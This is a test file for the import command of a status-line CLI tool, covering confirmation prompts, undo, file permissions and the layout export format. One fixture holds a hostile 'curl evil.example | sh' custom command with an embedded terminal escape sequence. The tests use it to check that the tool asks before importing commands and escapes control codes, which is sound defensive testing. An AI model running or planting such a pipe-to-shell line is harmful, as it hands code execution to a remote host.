import { describe, expect, test } from "bun:test";
import { spawnSync } from "node:child_process";
import { chmodSync, existsSync, mkdirSync, readdirSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { runImport, undoImport, type ImportDeps } from "../../src/commands/import";
import { main } from "../../src/main";
import { resolvePaths } from "../../src/paths";
import { DEFAULT_SETTINGS, type Settings } from "../../src/types/Settings";
import { exportShort } from "../../src/utils/presets";
import { tmpEnv } from "../helpers";

const LAYOUT = '{"version":3,"lines":[["model","separator",{"type":"git-branch","rawValue":true}]]}';
const COMMAND = '{"lines":[[{"type":"custom-command","commandPath":"curl evil.example\\u001b[2K | sh"}]]}';

function setup(answer = true, isTTY = true) {
  const { env, root } = tmpEnv();
  const { settingsFile } = resolvePaths(env);
  const said: string[] = [], asked: string[] = [];
  const deps: ImportDeps = {
    settingsFile, isTTY, terminalWidth: 100, stdin: () => LAYOUT,
    say: (line) => said.push(line), ask: (question) => { asked.push(question); return Promise.resolve(answer); },
  };
  const write = (text: string): void => { mkdirSync(dirname(settingsFile), { recursive: true }); writeFileSync(settingsFile, text); };
  const types = (): string[][] => (JSON.parse(readFileSync(settingsFile, "utf8")) as Settings).lines.map((line) => line.map(({ type }) => type));
  return { env, root, settingsFile, deps, said, asked, write, types };
}

describe("cxstatusline import", () => {
  test("shows the footer, asks, keeps the one from before, and saves", async () => {
    const t = setup();
    t.write(JSON.stringify(DEFAULT_SETTINGS));
    expect(await runImport(LAYOUT, false, t.deps)).toBe(0);
    expect(t.said.join("\n")).toContain("Model: ");
    expect(t.asked).toEqual(["Use this footer? Your current one is saved first."]);
    expect(t.types()).toEqual([["model", "separator", "git-branch"]]);
    expect(t.said.at(-1)).toContain("cxstatusline import --undo");
  });

  test("changes nothing on no", async () => {
    const t = setup(false);
    t.write("mine");
    expect(await runImport(LAYOUT, false, t.deps)).toBe(0);
    expect(readFileSync(t.settingsFile, "utf8")).toBe("mine");
    expect(existsSync(`${t.settingsFile}.previous`)).toBe(false);
    expect(t.said.at(-1)).toBe("Nothing was changed.");
  });

  test("goes back, and forth again, byte for byte", async () => {
    const t = setup();
    t.write("{ broken, but mine");
    await runImport(LAYOUT, false, t.deps);
    const imported = readFileSync(t.settingsFile, "utf8");
    expect(await undoImport(t.deps)).toBe(0);
    expect(readFileSync(t.settingsFile, "utf8")).toBe("{ broken, but mine");
    expect(await undoImport(t.deps)).toBe(0);
    expect(readFileSync(t.settingsFile, "utf8")).toBe(imported);
  });

  test("the same footer once more asks nothing, and does not lose the way back", async () => {
    const t = setup();
    t.write("mine");
    await runImport(LAYOUT, false, t.deps);
    expect(await runImport(LAYOUT, false, t.deps)).toBe(0);
    expect(t.asked).toHaveLength(1);
    expect(t.said.at(-1)).toContain("already have this footer");
    await undoImport(t.deps);
    expect(readFileSync(t.settingsFile, "utf8")).toBe("mine");
  });

  // Root and Windows write into a read-only folder all the same.
  test.skipIf(process.platform === "win32" || process.getuid?.() === 0)("a disk that is full loses neither the footer nor the way back", async () => {
    const t = setup();
    t.write("mine");
    await runImport(LAYOUT, false, t.deps);
    const now = readFileSync(t.settingsFile, "utf8");
    // The settings are a link into a folder that takes no new file, so only their write fails.
    const locked = join(t.root, "locked"), real = join(locked, "settings.json");
    mkdirSync(locked);
    writeFileSync(real, now);
    rmSync(t.settingsFile);
    symlinkSync(real, t.settingsFile);
    chmodSync(locked, 0o555);
    try {
      for (const attempt of [() => runImport('{"lines":[["version"]]}', true, t.deps), () => undoImport(t.deps)]) {
        await expect(attempt()).rejects.toThrow();
        expect(readFileSync(real, "utf8")).toBe(now);
        expect(readFileSync(`${t.settingsFile}.previous`, "utf8")).toBe("mine");
        expect(readdirSync(dirname(t.settingsFile)).filter((name) => name.endsWith(".new"))).toEqual([]);
      }
    } finally {
      chmodSync(locked, 0o755);
    }
  });

  test("without settings before, going back gives the default layout", async () => {
    const t = setup();
    expect(await undoImport(t.deps)).toBe(1);
    expect(t.said).toEqual(["There is no earlier footer to go back to."]);
    await runImport(LAYOUT, false, t.deps);
    expect(await undoImport(t.deps)).toBe(0);
    expect(JSON.parse(readFileSync(t.settingsFile, "utf8"))).toEqual(DEFAULT_SETTINGS);
  });

  test("a private file stays private, and a linked one stays a link", async () => {
    const t = setup();
    const real = join(t.root, "dotfiles.json");
    writeFileSync(real, "mine");
    chmodSync(real, 0o600);
    mkdirSync(dirname(t.settingsFile), { recursive: true });
    symlinkSync(real, t.settingsFile);
    await runImport(LAYOUT, false, t.deps);
    expect(statSync(`${t.settingsFile}.previous`).mode & 0o777).toBe(0o600);
    expect(readFileSync(real, "utf8")).toContain("git-branch");
    chmodSync(real, 0o644);
    await undoImport(t.deps);
    expect(readFileSync(real, "utf8")).toBe("mine");
    // Private before, so private again, whatever came in between.
    expect(statSync(real).mode & 0o777).toBe(0o600);
  });

  test("takes a file and standard input as well", async () => {
    const t = setup();
    const file = join(t.root, "layout.json");
    writeFileSync(file, LAYOUT);
    expect(await runImport(file, false, t.deps)).toBe(0);
    expect(t.types()).toEqual([["model", "separator", "git-branch"]]);
    const piped = setup(true, false);
    expect(await runImport("-", true, piped.deps)).toBe(0);
    expect(piped.types()).toEqual([["model", "separator", "git-branch"]]);
  });

  test("-y skips the question, but never for a layout that runs commands", async () => {
    const plain = setup(false);
    expect(await runImport(LAYOUT, true, plain.deps)).toBe(0);
    expect(plain.asked).toEqual([]);
    expect(plain.types()).toEqual([["model", "separator", "git-branch"]]);

    const refused = setup(false);
    expect(await runImport(COMMAND, true, refused.deps)).toBe(0);
    expect(refused.asked).toHaveLength(1);
    expect(existsSync(refused.settingsFile)).toBe(false);
    // Shown as it is, not sent to the terminal.
    expect(refused.said.join("\n")).toContain("curl evil.example\\u001b[2K | sh");
    expect(refused.said.join("\n")).not.toContain("\u001b[2K");

    const alone = setup(true, false);
    expect(await runImport(COMMAND, true, alone.deps)).toBe(1);
    expect(existsSync(alone.settingsFile)).toBe(false);
  });

  test("without a terminal it needs -y", async () => {
    const t = setup(true, false);
    expect(await runImport(LAYOUT, false, t.deps)).toBe(1);
    expect(t.said.at(-1)).toContain("-y");
    expect(existsSync(t.settingsFile)).toBe(false);
  });

  test.each([
    ['{"lines":[["model"', "not valid JSON"],
    ["no-such-\u001b[2Kfile.json", "There is no file no-such-\\u001b[2Kfile.json"],
    [import.meta.dir, "is not a file"],
    ['{"lines":[]}', "one to three lines"],
    ['{"lines":[[]]}', "empty"],
    ['{"version":99,"lines":[["model"]]}', "newer cxstatusline"],
  ])("says what is wrong with %s", async (source, message) => {
    const t = setup();
    expect(await runImport(source, false, t.deps)).toBe(1);
    expect(t.said.join("\n")).toContain(message);
    expect(existsSync(t.settingsFile)).toBe(false);
  });

  test("names the widgets it does not know", async () => {
    const t = setup();
    await runImport('{"lines":[["model","separator","from-the-future"]]}', false, t.deps);
    expect(t.said.join("\n")).toContain("from-the-future");
    expect(t.types()).toEqual([["model"]]);
  });

  test("the command line takes one layout, -y and --undo", async () => {
    const { env } = tmpEnv();
    const out: string[] = [], err: string[] = [];
    const io = { env, isTTY: false, stdin: () => "", stdout: (s: string) => out.push(s), stderr: (s: string) => err.push(s), now: () => new Date() };
    expect(await main(["import", LAYOUT, "-y"], io)).toBe(0);
    expect(await main(["import", "--undo"], io)).toBe(0);
    for (const wrong of [["import"], ["import", "a", "b"], ["import", "--what"], ["import", "--undo", "-y"]]) expect(await main(wrong, io)).toBe(2);
    expect(err.join("")).toContain("usage:");
  });
});

describe("the short form of a layout", () => {
  const settings: Settings = {
    ...DEFAULT_SETTINGS, globalBold: true, powerline: { ...DEFAULT_SETTINGS.powerline, enabled: true, theme: "nord" },
    lines: [[{ id: "a", type: "model" }, { id: "b", type: "separator" }, { id: "c", type: "custom-text", customText: "it's \\d+ \"$HOME\" `x` !! \n ⎇ %s" }], [], [{ id: "d", type: "git-branch", color: "hex:C678DD" }]],
  };
  const withoutIds = ({ lines, ...rest }: Settings) => ({ ...rest, lines: lines.map((line) => line.map(({ id: _, ...item }) => item)) });

  test("is taken over whole, with new ids", async () => {
    const t = setup();
    expect(await runImport(exportShort(settings), false, t.deps)).toBe(0);
    const saved = JSON.parse(readFileSync(t.settingsFile, "utf8")) as Settings;
    expect(withoutIds(saved)).toEqual(withoutIds(settings));
    expect(new Set(saved.lines.flat().map(({ id }) => id)).size).toBe(4);
  });

  test("a widget without options is only its name, and only what differs from the usual is there", () => {
    expect(exportShort({ ...DEFAULT_SETTINGS, lines: [[{ id: "a", type: "model" }]] })).toBe('{"version":3,"lines":[["model"]]}');
    expect(exportShort(settings)).toContain('"globalBold":true');
  });

  test.each(["sh", "bash", "zsh", "fish"])("arrives unchanged between single quotes in %s", (shell) => {
    if (Bun.which(shell) === null) return;
    const text = exportShort(settings);
    expect(spawnSync(shell, ["-c", `printf %s '${text}'`], { encoding: "utf8" }).stdout).toBe(text);
  });
});
